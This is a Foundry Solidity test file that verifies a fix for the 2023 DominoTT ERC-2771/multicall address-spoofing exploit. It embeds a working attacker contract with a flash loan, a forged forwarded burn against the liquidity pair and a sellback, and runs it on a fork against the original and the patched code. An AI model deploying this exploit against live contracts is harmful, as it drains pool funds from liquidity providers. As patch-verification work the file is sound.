// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the DominoTT (Dec 2023) ERC-2771 + Multicall address spoofing.
//
// The fix (patch/fix.diff) is thirdweb's "Patch extension/Multicall" change (#588):
// when multicall() is reached through a trusted forwarder (msg.sender != _msgSender()),
// every sub-call is delegatecalled with the verified _msgSender() appended, so the
// sub-call's trailing 20 bytes are the signer again instead of caller-chosen bytes.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain TokenERC20 implementation's exact compiler settings; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode. DominoTT (0x0DaB…3f90) is an EIP-1167 clone that
// delegatecalls the implementation 0xae5b…438d, so the implementation is etched.
//
// Run offline: _shared/run_poc.sh 2023-12-DominoTT_exp --match-path test/DominoTT_patch.sol -vv

interface IDPPAdvancedP {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IPairP {
    function sync() external;
}

interface IForwarderP {
    struct ForwardRequest {
        address from;
        address to;
        uint256 value;
        uint256 gas;
        uint256 nonce;
        bytes data;
    }

    function getNonce(address from) external view returns (uint256);
    function execute(ForwardRequest memory req, bytes memory signature) external payable returns (bool, bytes memory);
}

interface IDominoTTP is IERC20 {
    function burn(uint256 amount) external;
    function multicall(bytes[] memory data) external returns (bytes[] memory results);
}

IDominoTTP constant DOMINO = IDominoTTP(0x0DaBDC92aF35615443412A336344c591FaEd3f90);
IForwarderP constant FORWARDER = IForwarderP(0x7C4717039B89d5859c4Fbb85EDB19A6E2ce61171);
address constant PAIR = 0x4f34b914D687195A73318ccC58D56D242b4dCcF6;
IERC20 constant WBNB_P = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IPancakeRouter constant ROUTER = IPancakeRouter(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));
IDPPAdvancedP constant DODO_P = IDPPAdvancedP(0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476);

/// The DeFiHackLabs attack from test/DominoTT_exp.sol, moved into its own contract so it
/// can run against both versions (same request, same pre-computed signature).
contract DominoAttacker {
    address constant SIGNER = 0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266;

    function run() external {
        DOMINO.approve(address(ROUTER), type(uint256).max);
        WBNB_P.approve(address(ROUTER), type(uint256).max);
        DODO_P.flashLoan(0.5 * 1e18, 0, address(this), new bytes(1));
        WBNB_P.transfer(msg.sender, WBNB_P.balanceOf(address(this)));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        require(msg.sender == address(DODO_P), "Fail");
        _swap(address(WBNB_P), address(DOMINO), 0.5 * 1e18);

        uint256 amountToBurn = 1_970_000 * 1e18;
        bytes[] memory datas = new bytes[](1);
        datas[0] = abi.encodePacked(IDominoTTP.burn.selector, amountToBurn, PAIR);
        bytes memory dataMulti = abi.encodeWithSelector(IDominoTTP.multicall.selector, datas);

        IForwarderP.ForwardRequest memory req = IForwarderP.ForwardRequest({
            from: SIGNER,
            to: address(DOMINO),
            value: 0,
            gas: 5e6,
            nonce: FORWARDER.getNonce(SIGNER),
            data: dataMulti
        });
        bytes32 r = 0xc065407074ef2e05acdd73a1b1c96c6fa4215c8298f1b78b549d6849e3d84e47;
        bytes32 s = 0x5decf131b7477236ea72bb15dfb89ea226dff05cd173063e34fe9aea54e667f7;
        uint8 v = 27;
        FORWARDER.execute(req, abi.encodePacked(r, s, v));
        IPairP(PAIR).sync();
        _swap(address(DOMINO), address(WBNB_P), DOMINO.balanceOf(address(this)));

        WBNB_P.transfer(address(DODO_P), 0.5 * 1e18);
    }

    function _swap(address tokenIn, address tokenOut, uint256 amount) internal {
        address[] memory path = new address[](2);
        path[0] = tokenIn;
        path[1] = tokenOut;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}

contract DominoTTPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xae5be6d490c47c7417e91b7911d3a0ce3553438d.hex";
    address constant IMPLEMENTATION = 0xaE5be6d490C47c7417e91B7911d3A0Ce3553438d;
    bytes32 constant TYPEHASH =
        keccak256("ForwardRequest(address from,address to,uint256 value,uint256 gas,uint256 nonce,bytes data)");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 34_141_660 - 1);
        vm.label(address(DOMINO), "DominoTT");
        vm.label(IMPLEMENTATION, "TokenERC20 implementation");
        vm.label(PAIR, "DominoTT/WBNB pair");
    }

    function _applyPatch() internal {
        vm.etch(IMPLEMENTATION, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (DominoAttacker) {
        return new DominoAttacker{salt: bytes32(uint256(0xd0))}();
    }

    /// Control: on the original code the forwarded multicall burns the pair's DominoTT
    /// and the sellback drains its WBNB.
    function test_vulnerable_spoofedBurnDrainsPool() public {
        uint256 pairWbnbBefore = WBNB_P.balanceOf(PAIR);
        uint256 supplyBefore = DOMINO.totalSupply();
        DominoAttacker attacker = _newAttacker();
        attacker.run();
        uint256 profit = WBNB_P.balanceOf(address(this));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB lost", pairWbnbBefore - WBNB_P.balanceOf(PAIR), 18);
        emit log_named_decimal_uint("vulnerable: DTT burned", supplyBefore - DOMINO.totalSupply(), 18);
        assertGt(profit, 4.8 ether, "vulnerable pair should be drained");
        assertEq(supplyBefore - DOMINO.totalSupply(), 1_970_000 * 1e18, "pair's DTT burned");
    }

    /// The patched token: the same forwarded burn targets the signer, who holds no DTT,
    /// so it reverts and the pair keeps everything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWbnbBefore = WBNB_P.balanceOf(PAIR);
        uint256 pairDttBefore = DOMINO.balanceOf(PAIR);
        uint256 supplyBefore = DOMINO.totalSupply();
        DominoAttacker attacker = _newAttacker();

        vm.expectRevert(bytes("ERC20: burn amount exceeds balance"));
        attacker.run();

        emit log_named_decimal_uint("patched: pair WBNB", WBNB_P.balanceOf(PAIR), 18);
        emit log_named_decimal_uint("patched: pair DTT", DOMINO.balanceOf(PAIR), 18);
        assertEq(WBNB_P.balanceOf(PAIR), pairWbnbBefore, "pair WBNB unchanged");
        assertEq(DOMINO.balanceOf(PAIR), pairDttBefore, "pair DTT unchanged");
        assertEq(DOMINO.totalSupply(), supplyBefore, "no DTT burned");
        assertEq(WBNB_P.balanceOf(address(this)), 0, "attacker gets nothing");
    }

    /// A real meta-transaction still works: a signer's forwarded multicall transfers and
    /// burns the signer's own tokens, even with a spoofed address appended to a sub-call.
    function test_patched_forwardedMulticallActsForSigner() public {
        _applyPatch();
        (address user, uint256 key) = makeAddrAndKey("user");
        address bob = makeAddr("bob");
        _buyDtt(user, 0.1 ether);
        uint256 userBal = DOMINO.balanceOf(user);
        uint256 pairDtt = DOMINO.balanceOf(PAIR);
        uint256 supplyBefore = DOMINO.totalSupply();
        assertGt(userBal, 1000e18, "user bought DTT");

        bytes[] memory calls = new bytes[](2);
        calls[0] = abi.encodeWithSelector(IERC20.transfer.selector, bob, 100e18);
        // The attack's trick: a sub-call whose last 20 bytes name the pair.
        calls[1] = abi.encodePacked(IDominoTTP.burn.selector, uint256(50e18), PAIR);
        IForwarderP.ForwardRequest memory req = IForwarderP.ForwardRequest({
            from: user,
            to: address(DOMINO),
            value: 0,
            gas: 1e6,
            nonce: FORWARDER.getNonce(user),
            data: abi.encodeWithSelector(IDominoTTP.multicall.selector, calls)
        });
        FORWARDER.execute(req, _sign(key, req));

        assertEq(DOMINO.balanceOf(bob), 100e18, "bob received the forwarded transfer");
        assertEq(DOMINO.balanceOf(user), userBal - 150e18, "transfer and burn came out of the signer");
        assertEq(DOMINO.balanceOf(PAIR), pairDtt, "pair untouched");
        assertEq(DOMINO.totalSupply(), supplyBefore - 50e18, "50 DTT burned from the signer");
    }

    /// Direct (non-forwarded) multicall is unchanged.
    function test_patched_directMulticallStillWorks() public {
        _applyPatch();
        address user = makeAddr("user2");
        address bob = makeAddr("bob2");
        _buyDtt(user, 0.1 ether);
        uint256 userBal = DOMINO.balanceOf(user);

        bytes[] memory calls = new bytes[](2);
        calls[0] = abi.encodeWithSelector(IERC20.transfer.selector, bob, 10e18);
        calls[1] = abi.encodeWithSelector(IERC20.approve.selector, bob, 7e18);
        vm.prank(user);
        DOMINO.multicall(calls);

        assertEq(DOMINO.balanceOf(bob), 10e18);
        assertEq(DOMINO.balanceOf(user), userBal - 10e18);
        assertEq(DOMINO.allowance(user, bob), 7e18);
    }

    function _buyDtt(address who, uint256 wbnbIn) internal {
        deal(address(WBNB_P), who, wbnbIn);
        vm.startPrank(who);
        WBNB_P.approve(address(ROUTER), wbnbIn);
        address[] memory path = new address[](2);
        path[0] = address(WBNB_P);
        path[1] = address(DOMINO);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(wbnbIn, 0, path, who, block.timestamp);
        vm.stopPrank();
    }

    function _sign(uint256 key, IForwarderP.ForwardRequest memory req) internal view returns (bytes memory) {
        bytes32 domain = keccak256(
            abi.encode(
                keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"),
                keccak256("GSNv2 Forwarder"),
                keccak256("0.0.1"),
                block.chainid,
                address(FORWARDER)
            )
        );
        bytes32 structHash = keccak256(
            abi.encode(TYPEHASH, req.from, req.to, req.value, req.gas, req.nonce, keccak256(req.data))
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(key, keccak256(abi.encodePacked("\x19\x01", domain, structHash)));
        return abi.encodePacked(r, s, v);
    }
}
